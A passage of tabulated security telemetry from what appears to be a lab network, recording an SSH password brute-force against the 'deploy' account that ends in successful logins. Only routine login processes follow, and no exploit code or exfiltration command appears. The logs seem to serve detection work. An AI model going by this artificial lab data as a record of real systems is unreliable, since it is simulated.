| 05:24:32 | lab-app | auditd |  | exec:/usr/sbin/sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:24:32 | lab-app | auditd | lab-app/root | exec:sshd ×2 | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:24:32 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 05:24:34 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 33550 ssh2 | rare alert 5760 level 5 |
| 05:24:34 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 05:24:34 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 05:24:36 | lab-app | auth | lab-app/deploy | ssh:failed ×7 | Failed password for deploy from 10.20.20.138 port 33532 ssh2 | rare alert 5760 level 5 |
| 05:24:36 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 05:24:36 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 05:24:38 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 33532 ssh2 | alert 5763 level 10 |
| 05:24:38 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 05:24:39 | lab-app | zeek_conn |  | conn:tcp ×4 | 10.20.10.16:22 sent=252B | never seen in baseline |
| 05:24:39 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 05:24:40 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 33550 ssh2 | rare alert 5760 level 5 |
| 05:24:40 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 05:24:41 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 05:24:43 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 33550 ssh2 | rare alert 5760 level 5 |
| 05:24:43 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2499 bytes) | never seen in baseline |
| 05:24:43 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33542/6 (3239 bytes) | never seen in baseline |
| 05:24:43 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2251 bytes) | never seen in baseline |
| 05:24:43 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33550/6 (2903 bytes) | never seen in baseline |
| 05:24:43 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 05:24:45 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 05:24:47 | lab-app | auth | lab-app/deploy | ssh:failed ×3 | Failed password for deploy from 10.20.20.138 port 33532 ssh2 | rare alert 5760 level 5 |
| 05:24:47 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 33532 ssh2 [preauth] | alert 5758 level 8 |
| 05:24:47 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 05:24:47 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ ×2 | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 33550 ssh2 [preauth] | alert 5758 level 8 |
| 05:24:47 | lab-app | auth | lab-app/deploy | ssh:failed ×3 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 05:24:47 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 33542 ssh2 [preauth] | alert 5758 level 8 |
| 05:24:47 | lab-app | auth | lab-app/deploy | ssh:failed ×3 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 05:24:47 | lab-app | auth | lab-app/deploy | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 33530 ssh2 [preauth] | alert 5758 level 8 |
| 05:24:47 | lab-app | auth | lab-app/deploy | ssh:failed ×2 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 40111 level 10 |
| 05:24:47 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 05:24:58 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2491 bytes) | never seen in baseline |
| 05:24:58 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33530/6 (3239 bytes) | never seen in baseline |
| 05:24:58 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2499 bytes) | never seen in baseline |
| 05:24:58 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33532/6 (3239 bytes) | never seen in baseline |
| 05:24:58 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (1851 bytes) | never seen in baseline |
| 05:24:58 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:42634/6 (2435 bytes) | never seen in baseline |
| 05:24:58 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (1787 bytes) | never seen in baseline |
| 05:24:58 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33522/6 (2383 bytes) | never seen in baseline |
| 05:25:01 | lab-app | auditd | lab-app/root | audit_syscall:cron ×2 | cron | seen 15x in 4h of baseline |
| 05:25:13 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33522/6 (2383 bytes) | never seen in baseline |
| 05:25:13 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (1787 bytes) | never seen in baseline |
| 05:25:17 | lab-app | auth | lab-app/deploy | pam:sshd:authentication_failure ×7 | Dec 17 05:25:17 ip-10-20-10-16 sshd[8755]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ru | rare alert 5503 level 5 |
| 05:25:17 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:25:17 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=1271B | never seen in baseline |
| 05:25:17 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:25:17 | lab-app | zeek_conn |  | conn:tcp ×3 | 10.20.10.16:22 sent=1271B | never seen in baseline |
| 05:25:17 | lab-app | auditd | lab-app/root | exec:sshd ×2 | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:25:17 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 05:25:19 | lab-app | auth | lab-app/deploy | ssh:failed ×5 | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | rare alert 5760 level 5 |
| 05:25:19 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:42616/6 (3059 bytes) | never seen in baseline |
| 05:25:19 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 05:25:19 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33532/6 (492 bytes) | never seen in baseline |
| 05:25:19 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (376 bytes) | never seen in baseline |
| 05:25:19 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:33550/6 (804 bytes) | never seen in baseline |
| 05:25:19 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (648 bytes) | never seen in baseline |
| 05:25:19 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33530/6 (3239 bytes) | never seen in baseline |
| 05:25:19 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2491 bytes) | never seen in baseline |
| 05:25:19 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:42634/6 (3059 bytes) | never seen in baseline |
| 05:25:19 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 05:25:19 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:42632/6 (3059 bytes) | never seen in baseline |
| 05:25:19 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 05:25:19 | lab-app | auditd |  | audit_user_login:sshd" ×2 |  | never seen in baseline |
| 05:25:19 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 05:25:19 | lab-app | auditd |  | audit_user_login:sshd" ×2 |  | never seen in baseline |
| 05:25:21 | lab-app | auth | lab-app/deploy | ssh:failed | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | rare alert 5760 level 5 |
| 05:25:21 | lab-app | auditd |  | audit_user_auth:sshd ×3 |  | never seen in baseline |
| 05:25:21 | lab-app | auditd |  | audit_user_login:sshd" |  | never seen in baseline |
| 05:25:23 | lab-app | auth | lab-app/deploy | ssh:failed ×3 | Failed password for deploy from 10.20.20.138 port 42634 ssh2 | rare alert 5760 level 5 |
| 05:25:23 | lab-app | auditd |  | audit_user_login:sshd" ×3 |  | never seen in baseline |
| 05:25:23 | lab-app | zeek_conn |  | conn:tcp ×4 | 10.20.10.16:22 sent=252B | never seen in baseline |
| 05:25:23 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 05:25:25 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | rare alert 5760 level 5 |
| 05:25:25 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 05:25:25 | lab-app | auditd |  | audit_user_auth:sshd ×4 |  | never seen in baseline |
| 05:25:27 | lab-app | auth | lab-app/deploy | ssh:failed ×8 | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | rare alert 5760 level 5 |
| 05:25:27 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (500 bytes) | never seen in baseline |
| 05:25:27 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:42634/6 (624 bytes) | never seen in baseline |
| 05:25:27 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2363 bytes) | never seen in baseline |
| 05:25:27 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:42620/6 (3087 bytes) | never seen in baseline |
| 05:25:27 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 05:25:27 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:42632/6 (3059 bytes) | never seen in baseline |
| 05:25:27 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (240 bytes) | never seen in baseline |
| 05:25:27 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:33550/6 (336 bytes) | never seen in baseline |
| 05:25:27 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (2351 bytes) | never seen in baseline |
| 05:25:27 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:42616/6 (3059 bytes) | never seen in baseline |
| 05:25:27 | lab-app | auditd |  | audit_user_login:sshd" ×4 |  | never seen in baseline |
| 05:25:27 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 05:25:28 | lab-app | auth | lab-app/deploy | ssh:accepted ×2 | Accepted password for deploy from 10.20.20.138 port 42620 ssh2 | alert 40112 level 12 |
| 05:25:28 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 05:25:28 ip-10-20-10-16 sshd[8757]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 05:25:28 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 05:25:28 ip-10-20-10-16 (systemd)[8766]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 05:25:28 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 05:25:28 ip-10-20-10-16 sshd[8757]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:25:28 | lab-app | auditd |  | audit_user_auth:sshd ×3 |  | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | exec:/bin/systemctl | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment GSM_SKIP_SSH_AGENT_WORKAROUND=true | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:env ×4 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep -c ^processor /proc/cpuinfo | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:bc | bc | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f1 -d /proc/loadavg | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:date | /bin/date | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:python3.12 ×3 | /usr/bin/python3 /usr/bin/landscape-sysinfo | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:who | who -q | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:python3.12 | landscape-sysin | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:chmod | chmod 0644 /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cat | cat /run/motd.d/85-fwupd | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/90-updates-available | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep -q -m 1 . | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-fsck-at-reboot | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:mount | mount | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:gawk | awk | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep -v /dev/nbd | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dumpe2fs | dumpe2fs -h /dev/nvme0n1p1 | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cut | cut -d: -f 2- | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cut ×2 | cut | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cut | cut -d: -f 2- | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cut ×2 | cut -d( -f 1 | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | exec:cut | cut -d: -f 2- | seen 18x in 4h of baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:date | date -d +%s | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dumpe2fs | dumpe2fs -h /dev/nvme0n1p16 | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cut | cut | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | exec:cut ×2 | cut -d: -f 2- | seen 18x in 4h of baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | exec:cut ×2 | cut -d: -f 2- | seen 18x in 4h of baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | exec:cut ×3 | cut -d: -f 2- | seen 18x in 4h of baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 05:25:28 | lab-app | auditd |  | exec:cut | cut -d: -f 2- | seen 18x in 4h of baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:date | date -d +%s | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 05:25:28 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 05:25:29 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 05:25:29 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 05:25:30 | lab-app | auth | lab-app/deploy | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 42616 ssh2 | rare alert 5760 level 5 |
| 05:25:30 | lab-app | auditd |  | audit_user_login:sshd" ×3 |  | never seen in baseline |
| 05:25:32 | lab-app | auth | lab-app/deploy | ssh:failed ×3 | PAM 4 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | alert 2502 level 10 |
| 05:25:39 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:25:39 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 05:25:39 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:25:39 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 05:25:39 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 05:25:58 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened ×2 | Dec 17 05:25:58 ip-10-20-10-16 sshd[8888]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 05:25:58 | lab-app | auth | lab-app/deploy | ssh:accepted ×2 | Accepted password for deploy from 10.20.20.138 port 40702 ssh2 | alert 40112 level 12 |
| 05:25:58 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 05:25:58 ip-10-20-10-16 (systemd)[8892]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 05:25:58 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 05:25:58 ip-10-20-10-16 sshd[8888]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:25:58 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3567B | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:25:58 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 05:25:58 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 05:25:58 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 05:25:58 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 05:25:58 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:systemctl ×2 | systemctl | never seen in baseline |
| 05:25:58 | lab-app | auditd |  | exec:/bin/systemctl | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 34 --log-level info --log-target auto | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:env ×3 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:env | env | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:cat | cat /run/motd.d/85-fwupd | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/90-updates-available | never seen in baseline |
